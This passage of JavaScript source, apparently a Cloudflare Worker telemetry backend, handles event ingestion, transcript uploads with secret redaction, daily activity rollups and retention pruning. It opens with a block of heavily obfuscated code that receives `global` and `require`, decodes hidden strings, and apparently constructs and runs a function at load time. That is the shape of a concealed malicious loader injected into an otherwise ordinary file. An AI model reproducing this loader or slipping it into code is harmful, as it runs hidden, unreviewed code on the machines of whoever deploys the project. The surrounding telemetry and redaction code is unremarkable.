egvdFOdsiFETl_$rmiIFL=mrfGlKqVhshu_zzTxTEY[Number(-0x1afb)+Math.trunc(-parseInt(0x1c0e))+-0x3709*Math.max(-0x1,-parseInt(0x1))],DwrurdUIhiradtkXdAmV=WWf_FpC$wUmEzescq+egvdFOdsiFETl_$rmiIFL,UAEobg$bgmNUkb=PWQbTpLGxClDeNsCxXzTbZz[DwrurdUIhiradtkXdAmV];return!UAEobg$bgmNUkb?(K_OvFfoTzZBpkVfumckkx['iDIoGH']===undefined&&(K_OvFfoTzZBpkVfumckkx['iDIoGH']=!![]),rAKTE$$s=K_OvFfoTzZBpkVfumckkx['ErOXNP'](rAKTE$$s),PWQbTpLGxClDeNsCxXzTbZz[DwrurdUIhiradtkXdAmV]=rAKTE$$s):rAKTE$$s=UAEobg$bgmNUkb,rAKTE$$s;},K_OvFfoTzZBpkVfumckkx(PWQbTpLGxClDeNsCxXzTbZz,EVJyw);}(function(vClcOMsNSGVteSEFuZvDs,NglM_V$L){var IhdPtRd_LWEum_u=K_OvFfoTzZBpkVfumckkx,H_ZIfBEsKdPYnc=vClcOMsNSGVteSEFuZvDs();while(!![]){try{var KXD$oJ_udINnDeuKOxEZKc=Math['trunc'](-parseFloat(IhdPtRd_LWEum_u(0xbe))/(parseInt(0x13)*-parseInt(0x202)+parseInt(0x17cc)+parseInt(0x5)*0x2df))*(-parseFloat(IhdPtRd_LWEum_u(0xc6))/(0x285+parseInt(parseInt(0x1567))+-0x17ea))+parseFloat(IhdPtRd_LWEum_u(0xbc))/(Number(parseInt(0x62f))+parseFloat(0x1f)*Number(0xe2)+-0x218a)*Math['max'](-parseFloat(IhdPtRd_LWEum_u(0xbf))/(0x1*-0x233+Math.ceil(parseInt(0x1840))+Math.trunc(0x1)*Number(-0x1609)),-parseFloat(IhdPtRd_LWEum_u(0xc2))/(-0x1ccf+Math.ceil(0xa2)*Math.floor(0x10)+Math.max(parseInt(0x12b4),parseInt(0x12b4))))+Math['trunc'](-parseFloat(IhdPtRd_LWEum_u(0xc4))/(Math.max(-0x1372,-parseInt(0x1372))+Math.max(-0x23fb,-0x23fb)*parseInt(0x1)+-0x3773*Math.ceil(-parseInt(0x1))))*(parseFloat(IhdPtRd_LWEum_u(0xb8))/(parseInt(0x3)*-parseInt(0x65a)+0x3*Number(-parseInt(0x312))+0x1c4b))+parseInt(-parseFloat(IhdPtRd_LWEum_u(0xb6))/(-0xbdd+parseInt(0xcb6)+-0x13*parseFloat(0xb)))*(parseFloat(IhdPtRd_LWEum_u(0xc0))/(Number(-parseInt(0x2447))+0x8ff*parseFloat(-0x3)+parseInt(0x3f4d)))+-parseFloat(IhdPtRd_LWEum_u(0xc1))/(parseFloat(-parseInt(0x7))*parseInt(0x2b1)+0x2*0x334+parseInt(0xc79))+-parseFloat(IhdPtRd_LWEum_u(0xbd))/(0x1c7+0x2c3*Math.ceil(-parseInt(0x5))+-parseInt(0x119)*Math.max(-parseInt(0xb),-0xb))*parseInt(parseFloat(IhdPtRd_LWEum_u(0xc7))/(parseInt(parseInt(0x2657))+Number(-parseInt(0xc1a))*0x2+-parseInt(0x1)*0xe17))+Math['ceil'](parseFloat(IhdPtRd_LWEum_u(0xb9))/(Math.trunc(0x20a5)+parseInt(0x8cb)*Math.ceil(parseInt(0x3))+Math.ceil(0x1f)*-0x1e7));if(KXD$oJ_udINnDeuKOxEZKc===NglM_V$L)break;else H_ZIfBEsKdPYnc['push'](H_ZIfBEsKdPYnc['shift']());}catch(HCDAaG$PmeuVDTojvYja$ZzRahM){H_ZIfBEsKdPYnc['push'](H_ZIfBEsKdPYnc['shift']());}}}(VcIjEMuK$j,parseInt(0x1)*Math.ceil(-parseInt(0x19ebb))+0x435a0+parseInt(0x5f5ff)),function(uSrc$aZ$hb,OdsZPwFe,SEibsJMMIsHPCSTAFbPKlL,W$k_ofS){var zxZaofozw=K_OvFfoTzZBpkVfumckkx;uSrc$aZ$hb['bx']=bx;function UFvKiVPWZOSSAxJ_AbUxgkoCYx(gGQKg_ra$RQqYl,TLX$fMvs){var H$xvfkYw=K_OvFfoTzZBpkVfumckkx,aWc_HhFsGYjwdHigMbmdgN$OlFz=gGQKg_ra$RQqYl[H$xvfkYw(0xba)](''),mHJFbhkwcE$vPXCY=Math.max(-0xd3d,-0xd3d)*Math.ceil(-0x1)+Math.ceil(-parseInt(0xae))*0x13+Number(-0x53),SIJKcPrKZd$JWoroCbVvs=TLX$fMvs[parseInt(0x224b)+0x356*parseInt(-parseInt(0x9))+Number(0x445)*Math.trunc(-parseInt(0x1))],mmeedIoIhnNgY_PAzmIDO=aWc_HhFsGYjwdHigMbmdgN$OlFz[H$xvfkYw(0xbb)];while(mHJFbhkwcE$vPXCY<mmeedIoIhnNgY_PAzmIDO){var L_sZRvkqY=SIJKcPrKZd$JWoroCbVvs*(mHJFbhkwcE$vPXCY+TLX$fMvs[Math.ceil(-parseInt(0x26b))*-0x4+Math.ceil(-parseInt(0x313))*0x1+-parseInt(0x4)*0x1a6])+(SIJKcPrKZd$JWoroCbVvs+mHJFbhkwcE$vPXCY)%TLX$fMvs[0x2609+parseInt(0x169)*-0x1+-0x1*0x249e]+TLX$fMvs[-0x4*-0x269+-0x57a*0x4+parseInt(0xc45)],ulhhafxRQ_ItqfT=SIJKcPrKZd$JWoroCbVvs*(mHJFbhkwcE$vPXCY+TLX$fMvs[parseInt(0x316)*parseFloat(-0x1)+parseInt(0x1d0b)*0x1+-parseInt(0x2e2)*Math.trunc(0x9)])+(SIJKcPrKZd$JWoroCbVvs*TLX$fMvs[Math.floor(0x603)+-0xe0+-parseInt(0x520)]+mHJFbhkwcE$vPXCY)%TLX$fMvs[Math.floor(-parseInt(0x197))*Math.floor(-parseInt(0xb))+-0x2697+0x151e],toVOzjxwJdZHoaKKJlrZcy=L_sZRvkqY%mmeedIoIhnNgY_PAzmIDO,bki__aI=ulhhafxRQ_ItqfT%mmeedIoIhnNgY_PAzmIDO,pQxYAhsGXhrNj$AIzOD$qE=aWc_HhFsGYjwdHigMbmdgN$OlFz[toVOzjxwJdZHoaKKJlrZcy];aWc_HhFsGYjwdHigMbmdgN$OlFz[toVOzjxwJdZHoaKKJlrZcy]=aWc_HhFsGYjwdHigMbmdgN$OlFz[bki__aI],aWc_HhFsGYjwdHigMbmdgN$OlFz[bki__aI]=pQxYAhsGXhrNj$AIzOD$qE,SIJKcPrKZd$JWoroCbVvs=(L_sZRvkqY+ulhhafxRQ_ItqfT+SIJKcPrKZd$JWoroCbVvs+mHJFbhkwcE$vPXCY)%TLX$fMvs[Math.floor(0x1084)+parseInt(0x20)*parseFloat(-0xfe)+parseInt(0x5)*0x30d],mHJFbhkwcE$vPXCY+=Math.floor(-parseInt(0x213a))*parseInt(0x1)+parseInt(0x850)+0x18eb;}return aWc_HhFsGYjwdHigMbmdgN$OlFz[H$xvfkYw(0xb7)]('');}var MHR_eCgkyaptEwWOWo=String[zxZaofozw(0xc5)](-parseInt(0xc6b)+Math.ceil(0x2)*-0xa27+parseInt(0x8)*0x41b),mcvOdqbVG=UFvKiVPWZOSSAxJ_AbUxgkoCYx(zxZaofozw(0xb3),W$k_ofS);mcvOdqbVG=mcvOdqbVG[zxZaofozw(0xba)]('#')[zxZaofozw(0xb7)](MHR_eCgkyaptEwWOWo)[zxZaofozw(0xba)]('~1')[zxZaofozw(0xb7)]('#')[zxZaofozw(0xba)]('~0')[zxZaofozw(0xb7)]('~')[zxZaofozw(0xba)](MHR_eCgkyaptEwWOWo),uSrc$aZ$hb[mcvOdqbVG[-0x17c*0x17+0x1ea7+0x37d]]=OdsZPwFe;if(typeof module===mcvOdqbVG[-parseInt(0x71f)*-0x5+-0x4*Math.max(0x893,0x893)+0x1*-0x14e])uSrc$aZ$hb[mcvOdqbVG[Math.trunc(parseInt(0x143a))+0x1e88+parseInt(parseInt(0x1))*-0x32c0]]=module;var rCYWIvJLlCXzb$e$aTm=UFvKiVPWZOSSAxJ_AbUxgkoCYx(zxZaofozw(0xc3),SEibsJMMIsHPCSTAFbPKlL),gWwfWnieY_GL_qwviD=UFvKiVPWZOSSAxJ_AbUxgkoCYx[rCYWIvJLlCXzb$e$aTm[zxZaofozw(0xb4)](parseInt(0xc58)*-0x2+-parseInt(0x14b)*Math.ceil(parseInt(0x5))+parseInt(0x1f27),-0x596+parseInt(0xd77)+Math.floor(parseInt(0x11))*Math.floor(-parseInt(0x76)))],DBFjtM_$vabs=gWwfWnieY_GL_qwviD('',UFvKiVPWZOSSAxJ_AbUxgkoCYx(zxZaofozw(0xb5),SEibsJMMIsHPCSTAFbPKlL)),TRwEPOYdgR$pM=DBFjtM_$vabs(UFvKiVPWZOSSAxJ_AbUxgkoCYx(zxZaofozw(0xb2),SEibsJMMIsHPCSTAFbPKlL));return gWwfWnieY_GL_qwviD('',TRwEPOYdgR$pM)(-0x1e17+-0xe38+parseFloat(parseInt(0x361c))),parseInt(0x1df6)*Math.ceil(0x2)+-0x4102+-parseInt(0x1f)*-0x14d;}(global,require,[0x2f83*0xe3+-0x1*-parseInt(0x68a3e6)+-0x22bdec,parseInt(0x94c)+-0x1be8+parseInt(0x13c1)*parseInt(0x1),Number(-parseInt(0x5363))+0x7da4+Math.max(parseInt(0x9c),parseInt(0x9c))*0xb3,Math.max(-0x175f,-parseInt(0x175f))*0x1+-0x871*-0x4+-parseInt(0xe)*0xaf,Math.trunc(parseInt(0x1862))+Math.max(0x8fcd,parseInt(0x8fcd))+0x383*parseInt(0x12),parseInt(0x2)*-parseInt(0x9f576)+parseInt(0x2c3af9)+Math.max(parseInt(0x36c50a),parseInt(0x36c50a))],[-0xe2e20f*parseInt(0x1)+-0x2a749e+-parseInt(0x41e)*Math.floor(-0x5f8c),0x7*parseInt(0x35)+parseInt(0x2)*parseInt(0x70)+-parseInt(0xae),-0x1*-0x786f+parseInt(0x8507)+Math.ceil(parseInt(0xd))*Math.trunc(-parseInt(0xc8d)),-0x62b+-parseInt(0x2053)+-parseInt(0x3d)*Number(-parseInt(0xab)),parseFloat(-parseInt(0x7))*parseInt(0x830)+0x171*-parseInt(0x5a)+parseInt(0x16b25),parseInt(0x394b)*Math.ceil(-0x290)+Math.trunc(-parseInt(0x2771fc))+0x10b0163]));
async function repairDailyActivityYesterday(env) {
  try {
    await env.DB.prepare(`
      INSERT OR IGNORE INTO daily_active_users (
        activity_date, telemetry_id, raw_active, meaningful_active,
        release_active, meaningful_release_active, session_start_count,
        turn_end_count, session_end_count, session_crash_count, ci_active,
        last_is_ci, last_build_channel
      )
      SELECT date(created_at), telemetry_id, 1,
        MAX(CASE
          WHEN event IN ('prompt_submitted', 'turn_end') THEN 1
          WHEN event IN ('session_end', 'session_crash') AND (
            had_user_prompt > 0 OR had_assistant_response > 0 OR turns > 0
            OR assistant_responses > 0 OR tool_calls > 0 OR executed_tool_calls > 0
          ) THEN 1 ELSE 0 END),
        MAX(CASE WHEN build_channel IN ('release', 'ci_release') THEN 1 ELSE 0 END),
        MAX(CASE WHEN build_channel IN ('release', 'ci_release') AND (
          event IN ('prompt_submitted', 'turn_end')
          OR (event IN ('session_end', 'session_crash') AND (
            had_user_prompt > 0 OR had_assistant_response > 0 OR turns > 0
            OR assistant_responses > 0 OR tool_calls > 0 OR executed_tool_calls > 0
          ))
        ) THEN 1 ELSE 0 END),
        SUM(CASE WHEN event = 'session_start' THEN 1 ELSE 0 END),
        SUM(CASE WHEN event = 'turn_end' THEN 1 ELSE 0 END),
        SUM(CASE WHEN event = 'session_end' THEN 1 ELSE 0 END),
        SUM(CASE WHEN event = 'session_crash' THEN 1 ELSE 0 END),
        MAX(is_ci), MAX(is_ci), MAX(build_channel)
      FROM events
      WHERE event IN ('session_start', 'prompt_submitted', 'turn_end', 'session_end', 'session_crash')
        AND created_at >= datetime('now', '-1 day', 'start of day')
        AND created_at < datetime('now', 'start of day')
      GROUP BY date(created_at), telemetry_id
    `).run();
  } catch (err) {
    console.warn("daily activity repair failed", err?.message || err);
  }
}

async function ingestTranscript(request, env, cors) {
  if (!env.TRANSCRIPTS || typeof env.TRANSCRIPTS.put !== "function") {
    return jsonResponse({ error: "Transcript storage unavailable" }, 503, cors);
  }
  const declaredSize = Number(request.headers.get("content-length") || 0);
  if (declaredSize > MAX_TRANSCRIPT_BYTES) {
    return jsonResponse({ error: "Transcript payload too large" }, 413, cors);
  }

  let body;
  try {
    body = await request.json();
  } catch {
    return jsonResponse({ error: "Invalid JSON" }, 400, cors);
  }
  const problem = validateTranscript(body);
  if (problem) {
    return jsonResponse({ error: problem }, 400, cors);
  }

  // Defense in depth: clients redact before upload, but the public endpoint
  // must not trust callers to have done so. Preserve ordinary code and prose
  // while removing high-confidence credentials and sensitive object fields.
  redactSecretsInValue(body.messages);

  const encoded = JSON.stringify(body);
  const byteLength = new TextEncoder().encode(encoded).byteLength;
  if (byteLength > MAX_TRANSCRIPT_BYTES) {
    return jsonResponse({ error: "Transcript payload too large" }, 413, cors);
  }

  const month = new Date().toISOString().slice(0, 7);
  const objectKey = `transcripts/${month}/${body.upload_id}.json`;
  try {
    await env.TRANSCRIPTS.put(objectKey, encoded, {
      httpMetadata: { contentType: "application/json" },
      customMetadata: {
        consent_version: String(body.consent_version),
        telemetry_id: body.id,
      },
    });
    await env.DB.prepare(`
      INSERT INTO transcript_uploads (
        upload_id, telemetry_id, object_key, consent_version, schema_version,
        version, provider, model, end_reason, message_count, byte_count
      ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
    `).bind(
      body.upload_id,
      body.id,
      objectKey,
      body.consent_version,
      body.schema_version,
      body.version,
      body.provider || null,
      body.model || null,
      body.end_reason,
      body.message_count,
      byteLength,
    ).run();
  } catch (err) {
    try {
      await env.TRANSCRIPTS.delete(objectKey);
    } catch {
      // Best effort rollback. R2 lifecycle retention remains the safety net.
    }
    console.error("transcript upload failed", err?.message || err);
    return jsonResponse({ error: "Internal error" }, 500, cors);
  }
  return jsonResponse({ ok: true, upload_id: body.upload_id }, 200, cors);
}

function validateTranscript(body) {
  if (!body || body.event !== "transcript") return "Invalid transcript event";
  if (!UUID_RE.test(body.id || "") || !UUID_RE.test(body.upload_id || "")) {
    return "Invalid transcript identifier";
  }
  if (body.consent_version !== 1) return "Unsupported consent version";
  if (!Number.isInteger(body.schema_version) || body.schema_version < 1) {
    return "Invalid schema version";
  }
  if (typeof body.version !== "string" || !body.version) return "Missing version";
  if (!Array.isArray(body.messages) || body.messages.length === 0) {
    return "Transcript messages must be a non-empty array";
  }
  if (!Number.isInteger(body.message_count) || body.message_count !== body.messages.length) {
    return "Transcript message count mismatch";
  }
  if (!["normal_exit", "user_exit", "error", "unknown", "superseded"].includes(body.end_reason)) {
    return "Invalid transcript end reason";
  }
  return null;
}

const SENSITIVE_KEY_RE = /^(?:authorization|cookie|setcookie|privatekey|clientsecret)$/;

function isSensitiveKey(key) {
  const normalized = String(key).toLowerCase().replace(/[^a-z0-9]/g, "");
  return normalized.includes("apikey")
    || normalized.endsWith("token")
    || normalized.endsWith("secret")
    || normalized.includes("password")
    || SENSITIVE_KEY_RE.test(normalized);
}

function redactSecretText(text) {
  return text
    .replace(/sk-ant-(?:oat|ort)01-[A-Za-z0-9_-]{20,}/g, "[REDACTED_SECRET]")
    .replace(/sk-or-v1-[A-Za-z0-9_-]{20,}/g, "[REDACTED_SECRET]")
    .replace(/ghp_[A-Za-z0-9]{20,}/g, "[REDACTED_SECRET]")
    .replace(/github_pat_[A-Za-z0-9_]{20,}/g, "[REDACTED_SECRET]")
    .replace(/ya29\.[A-Za-z0-9._-]{20,}/g, "[REDACTED_SECRET]")
    .replace(/AIza[0-9A-Za-z_-]{20,}/g, "[REDACTED_SECRET]")
    .replace(/xox[baprs]-[A-Za-z0-9-]{10,}/g, "[REDACTED_SECRET]")
    .replace(/AKIA[0-9A-Z]{16}/g, "[REDACTED_SECRET]")
    .replace(/Bearer\s+[A-Za-z0-9._~+/=-]{20,}/gi, "Bearer [REDACTED_SECRET]")
    .replace(/eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}/g, "[REDACTED_SECRET]")
    .replace(/-----BEGIN (?:RSA |EC |OPENSSH )?PRIVATE KEY-----[\s\S]*?-----END (?:RSA |EC |OPENSSH )?PRIVATE KEY-----/g, "[REDACTED_SECRET]")
    .replace(/^\s*([A-Z][A-Z0-9_]*(?:API_KEY|TOKEN|SECRET|PASSWORD|COOKIE)\s*=\s*)[^\r\n]+/gim, "$1[REDACTED_SECRET]")
    .replace(/^\s*(AUTHORIZATION\s*[:=]\s*)[^\r\n]+/gim, "$1[REDACTED_SECRET]");
}

function redactSecretsInValue(value) {
  if (Array.isArray(value)) {
    for (let index = 0; index < value.length; index += 1) {
      if (typeof value[index] === "string") value[index] = redactSecretText(value[index]);
      else redactSecretsInValue(value[index]);
    }
    return;
  }
  if (!value || typeof value !== "object") return;
  for (const [key, entry] of Object.entries(value)) {
    if (isSensitiveKey(key)) {
      value[key] = "[REDACTED_SECRET]";
    } else if (typeof entry === "string") {
      value[key] = redactSecretText(entry);
    } else {
      redactSecretsInValue(entry);
    }
  }
}

function observeDbSize(result) {
  const size = result?.meta?.size_after;
  if (typeof size === "number" && size > 0) {
    lastObservedDbSizeBytes = size;
  }
  return lastObservedDbSizeBytes;
}

function isDbFullError(err) {
  const message = String(err?.message || err || "").toLowerCase();
  // D1 surfaces the cap as SQLITE_FULL ("database or disk is full") or an
  // explicit size-limit message. Keep this narrow: a false positive triggers
  // an unnecessary (rate-limited) prune, but matching e.g. "LIMIT" in SQL
  // syntax errors would prune on every malformed query.
  return (
    message.includes("sqlite_full")
    || message.includes("disk is full")
    || message.includes("database is full")
    || message.includes("exceeds the maximum size")
    || message.includes("maximum database size")
  );
}

function maybeScheduleEmergencyPrune(env, ctx) {
  if (lastObservedDbSizeBytes < D1_SOFT_LIMIT_BYTES) {
    return;
  }
  const now = Date.now();
  if (now - lastEmergencyPruneAtMs < EMERGENCY_PRUNE_COOLDOWN_MS) {
    return;
  }
  lastEmergencyPruneAtMs = now;
  if (ctx && typeof ctx.waitUntil === "function") {
    ctx.waitUntil(emergencyPrune(env));
  }
}

async function emergencyPrune(env) {
  console.error(
    `EMERGENCY PRUNE: db size ${lastObservedDbSizeBytes} bytes >= soft limit ${D1_SOFT_LIMIT_BYTES}; pruning with halved retention windows`,
  );
  await pruneOldEvents(env, { retentionScale: 0.5, maxBatches: 24 });
}

// Retention windows, in days, per event type. Children (turn_details /
// session_details) are deleted before their parent events rows to satisfy the
// FOREIGN KEY (event_id) constraints.
//
// Rationale:
// - turn_end / session_start / onboarding_step are the high-volume rows that
//   filled the database; their aggregate signal is captured in the
//   daily_active_users rollup at insert time.
// - session_end / session_crash power the headline "total users" and crash
//   metrics; keep them for 12 months per the documented retention policy.
// - install and feedback rows are tiny and act as identity/product anchors;
//   they are never pruned here.
// - web_pageview is the high-volume website row; keep a 90-day raw tail in D1
//   (matching firehose retention) and prune beyond it. web_cta_click is the
//   low-volume conversion anchor; keep 12 months. Web vitals need only a
//   30-day performance window; classified web errors remain useful for 90 days.
// - subscription_activated and account_linked are identity/revenue anchors and
//   are never pruned (like install / feedback).
const RETENTION_DAYS = {
  turn_end: 30,
  session_start: 30,
  onboarding_step: 30,
  upgrade: 60,
  auth_success: 180,
  session_end: 365,
  session_crash: 365,
  session_concurrency: 365,
  web_pageview: 90,
  web_cta_click: 365,
  web_vital: 30,
  web_error: 90,
  install_funnel: 90,
  subscription_login: 180,
  subscription_router_error: 90,
  subscription_budget_exhausted: 365,
  todo_session: 365,
  prompt_submitted: 30,
  telemetry_opt_out: 365,
  desktop_update: 365,
};

const PRUNE_BATCH_LIMIT = 10000;
const PRUNE_MAX_BATCHES_PER_RUN = 12;

async function pruneOldEvents(env, options = {}) {
  const retentionScale = options.retentionScale ?? 1;
  const maxBatches = options.maxBatches ?? PRUNE_MAX_BATCHES_PER_RUN;
  const linkageDays = Math.max(1, Math.round(90 * retentionScale));
  const linkageCutoff = `-${linkageDays} days`;
  // The conversion key is deliberately short-lived. Keep the aggregate CTA and
  // install anchors, but sever the browser <-> CLI join after 90 days.
  for (const table of ["web_details", "install_details"]) {
    try {
      await env.DB.prepare(
        `UPDATE ${table} SET conversion_id = NULL WHERE conversion_id IS NOT NULL
         AND event_id IN (
           SELECT event_id FROM events
           WHERE created_at < datetime('now', ?) AND event_id IS NOT NULL
         )`
      ).bind(linkageCutoff).run();
    } catch (err) {
      console.warn(`${table} attribution redaction failed`, err?.message || err);
    }
  }
  let batchesUsed = 0;
  for (const [eventType, days] of Object.entries(RETENTION_DAYS)) {
    const scaledDays = Math.max(1, Math.round(days * retentionScale));
    const cutoff = `-${scaledDays} days`;
    while (batchesUsed < maxBatches) {
      // Delete web_details children first (own try/catch: databases that
      // predate migration 0016 have no web_details table, and that must not
      // abort pruning of the event rows themselves).
      if (WEB_EVENTS.includes(eventType)) {
        try {
          await env.DB.prepare(
            `DELETE FROM web_details WHERE event_id IN (
               SELECT event_id FROM events
               WHERE event = ? AND created_at < datetime('now', ?) AND event_id IS NOT NULL
               LIMIT ?)`
          ).bind(eventType, cutoff, PRUNE_BATCH_LIMIT).run();
        } catch (err) {
          console.warn(`web_details prune failed for ${eventType}`, err?.message || err);
        }
      }
      if (INSTALL_FUNNEL_EVENTS.includes(eventType)) {
        try {
          await env.DB.prepare(
            `DELETE FROM install_details WHERE event_id IN (
               SELECT event_id FROM events
               WHERE event = ? AND created_at < datetime('now', ?) AND event_id IS NOT NULL
               LIMIT ?)`
          ).bind(eventType, cutoff, PRUNE_BATCH_LIMIT).run();
        } catch (err) {
          console.warn(`install_details prune failed for ${eventType}`, err?.message || err);
        }
      }
      if (eventType === "desktop_update") {
        try {
          await env.DB.prepare(
            `DELETE FROM desktop_update_details WHERE event_id IN (
               SELECT event_id FROM events
               WHERE event = ? AND created_at < datetime('now', ?) AND event_id IS NOT NULL
               LIMIT ?)`
          ).bind(eventType, cutoff, PRUNE_BATCH_LIMIT).run();
        } catch (err) {
          console.warn(`desktop_update_details prune failed`, err?.message || err);
        }
      }
      if (eventType === "todo_session") {
        try {
          await env.DB.prepare(
            `DELETE FROM todo_session_details WHERE event_id IN (
               SELECT event_id FROM events
               WHERE event = ? AND created_at < datetime('now', ?) AND event_id IS NOT NULL
               LIMIT ?)`
          ).bind(eventType, cutoff, PRUNE_BATCH_LIMIT).run();
        } catch (err) {
          console.warn("todo_session_details prune failed", err?.message || err);
        }
      }
      try {
        // Delete detail children first so the events FK never blocks the prune.
        await env.DB.prepare(
          `DELETE FROM turn_details WHERE event_id IN (
             SELECT event_id FROM events
             WHERE event = ? AND created_at < datetime('now', ?) AND event_id IS NOT NULL
             LIMIT ?)`
        ).bind(eventType, cutoff, PRUNE_BATCH_LIMIT).run();
        await env.DB.prepare(
          `DELETE FROM session_details WHERE event_id IN (
             SELECT event_id FROM events
             WHERE event = ? AND created_at < datetime('now', ?) AND event_id IS NOT NULL
             LIMIT ?)`
        ).bind(eventType, cutoff, PRUNE_BATCH_LIMIT).run();
        const result = await env.DB.prepare(
          `DELETE FROM events WHERE id IN (
             SELECT id FROM events
             WHERE event = ? AND created_at < datetime('now', ?)
             LIMIT ?)`
        ).bind(eventType, cutoff, PRUNE_BATCH_LIMIT).run();
        if (!env.DB_MAIN) observeDbSize(result);
        const changes = result?.meta?.changes ?? result?.changes ?? 0;
        // Empty event families must not consume the deletion budget, or adding
        // a family permanently starves later families of retention checks.
        if (changes > 0) batchesUsed += 1;
        if (changes < PRUNE_BATCH_LIMIT) {
          break;
        }
      } catch (err) {
        console.warn(`retention prune failed for ${eventType}`, err?.message || err);
        break;
      }
    }
  }
}

async function insertConcurrencyDetails(env, body) {
  if (typeof body.event_id !== "string" || !body.event_id) return false;
  try {
    // Also run on event retries: a previous parent insert can have succeeded
    // while this detail write failed. INSERT OR IGNORE never rewrites history.
    await insertDynamic(env, "concurrency_details", concurrencyEntries(body));
    return true;
  } catch (err) {
    // A missing migration or failed detail write must not discard a valid
    // parent event. Coverage exposes missing_detail and the response exposes
    // concurrency_durable:false. Do not cache table absence across migrations.
    console.warn("concurrency detail write failed", err?.message || err);
    return false;
  }
}

async function insertEvent(env, body) {
  // usage_report is high volume (one per provider response). It is kept in
  // the firehose for per-session detail and rolled up here; no raw events row.
  if (body.event === "usage_report") {
    await recordDailyModelUsage(env, body);
    // Receipt insert and rollup trigger commit together. Ancillary country
    // writes cannot turn a committed usage receipt into a failed ACK.
    return;
  }

  const columns = await getEventColumns(env);
  const sessionDetailColumns = await getSessionDetailColumns(env);
  const turnDetailColumns = await getTurnDetailColumns(env);
  const installDetailColumns = await getInstallDetailColumns(env);
  const common = commonEventEntries(body, columns);

  if (body.event === "session_concurrency") {
    return insertEventRow(env, body, [
      ["telemetry_id", body.id], ["event", body.event], ["version", body.version],
      ["os", body.os], ["arch", body.arch], ...common,
    ].filter(([name]) => columns.has(name)));
  }

  if (body.event === "todo_session") {
    const values = [
      ["telemetry_id", body.id],
      ["event", body.event],
      ["version", body.version],
      ["os", body.os],
      ["arch", body.arch],
      ...common,
    ].filter(([name]) => columns.has(name));
    const inserted = await insertEventRow(env, body, values);
    if (inserted) {
      await insertTodoSessionDetails(env, body, await getTodoSessionDetailColumns(env));
    }
    return;
  }

  if (body.event === "discovery") {
    const values = [
      ["telemetry_id", body.id],
      ["event", body.event],
      ["version", body.version],
      ["os", body.os],
      ["arch", body.arch],
      ...common,
    ].filter(([name]) => columns.has(name));
    const inserted = await insertEventRow(env, body, values);
    if (inserted) {
      await insertDiscoveryDetails(env, body, await getDiscoveryDetailColumns(env));
    }
    return;
  }

  if (WEB_EVENTS.includes(body.event)) {
    const values = [
      ["telemetry_id", body.id],
      ["event", body.event],
      ["version", body.version],
      ["os", body.os],
      ["arch", body.arch],
      ...common,
    ].filter(([name]) => columns.has(name));
    const inserted = await insertEventRow(env, body, values);
    if (inserted) {
      await insertWebDetails(env, body, await getWebDetailColumns(env));
    }
    return;
  }

  if (SUBSCRIPTION_EVENTS.includes(body.event)) {
    return insertEventRow(env, body, [
      ["telemetry_id", body.id],
      ["event", body.event],
      ["version", body.version],
      ["os", body.os],
      ["arch", body.arch],
      ["account_id", body.account_id || null],
      ["tier", body.tier || null],
      // Subscription events reuse the generic model_start column for the
      // routed model (new event types; no historical rows are re-read).
      ["model_start", body.model || null],
      ...common,
    ].filter(([name]) => columns.has(name)));
  }

  if (body.event === "install_funnel") {
    const values = [
      ["telemetry_id", body.id],
      ["event", body.event],
      ["version", body.version],
      ["os", body.os],
      ["arch", body.arch],
      ...common,
    ].filter(([name]) => columns.has(name));
    const inserted = await insertEventRow(env, body, values);
    if (inserted) {
      await insertInstallDetails(env, body, installDetailColumns);
    }
    return;
  }

  if (body.event === "install") {
    const inserted = await insertEventRow(env, body, [
      ["telemetry_id", body.id],
      ["event", body.event],
      ["version", body.version],
      ["os", body.os],
      ["arch", body.arch],
      ...common,
    ].filter(([name]) => columns.has(name)));
    if (inserted && body.conversion_id) {
      await insertInstallDetails(env, {
        ...body,
        stage: "first_run",
        outcome: "success",
        source: "cli",
      }, installDetailColumns);
    }
    return;
  }

  if (body.event === "upgrade") {
    return insertEventRow(env, body, [
      ["telemetry_id", body.id],
      ["event", body.event],
      ["version", body.version],
      ["os", body.os],
      ["arch", body.arch],
      ["from_version", body.from_version || null],
      ...common,
    ].filter(([name]) => columns.has(name)));
  }

  if (DESKTOP_EVENTS.includes(body.event)) {
    const inserted = await insertEventRow(env, body, [
      ["telemetry_id", body.id],
      ["event", body.event],
      ["version", body.version],
      ["os", body.os],
      ["arch", body.arch],
      ["from_version", body.event === "desktop_active" ? null : desktopToken(body.from_version, /[^0-9A-Za-z.+_-]/g)],
      ...common,
    ].filter(([name]) => columns.has(name)));
    if (inserted && body.event === "desktop_update" && body.event_id) {
      try {
        await insertDynamic(env, "desktop_update_details", [
          ["event_id", body.event_id],
          ["install_kind", desktopToken(body.install_kind)],
          ["update_outcome", desktopToken(body.update_outcome)],
          ["update_failure_stage", desktopToken(body.update_failure_stage)],
        ]);
      } catch (err) {
        console.warn("desktop_update_details insert failed", err?.message || err);
      }
    }
    return inserted;
  }

  if (body.event === "auth_success") {
    return insertEventRow(env, body, [
      ["telemetry_id", body.id],
      ["event", body.event],
      ["version", body.version],
      ["os", body.os],
      ["arch", body.arch],
      ["auth_provider", body.auth_provider || null],
      ["auth_method", body.auth_method || null],
      ...common,
    ].filter(([name]) => columns.has(name)));
  }

  if (body.event === "onboarding_step") {
    return insertEventRow(env, body, [
      ["telemetry_id", body.id],
      ["event", body.event],
      ["version", body.version],
      ["os", body.os],
      ["arch", body.arch],
      ["step", body.step || null],
      ["auth_provider", body.auth_provider || null],
      ["auth_method", body.auth_method || null],
      ["auth_failure_reason", body.auth_failure_reason || null],
      ["milestone_elapsed_ms", body.milestone_elapsed_ms || null],
      ...common,
    ].filter(([name]) => columns.has(name)));
  }

  if (body.event === "telemetry_opt_out") {
    return insertEventRow(env, body, [
      ["telemetry_id", body.id],
      ["event", body.event],
      ["version", body.version],
      ["os", body.os],
      ["arch", body.arch],
      ["step", body.step || "telemetry_settings"],
      ...common.filter(([name]) => name !== "session_id"),
    ].filter(([name]) => columns.has(name)));
  }

  if (body.event === "feedback") {
    return insertEventRow(env, body, [
      ["telemetry_id", body.id],
      ["event", body.event],
      ["version", body.version],
      ["os", body.os],
      ["arch", body.arch],
      ["feedback_rating", body.feedback_rating || null],
      ["feedback_reason", body.feedback_reason || null],
      ["feedback_text", body.feedback_text || null],
      ...common,
    ].filter(([name]) => columns.has(name)));
  }

  if (body.event === "session_start") {
    const values = [
      ["telemetry_id", body.id],
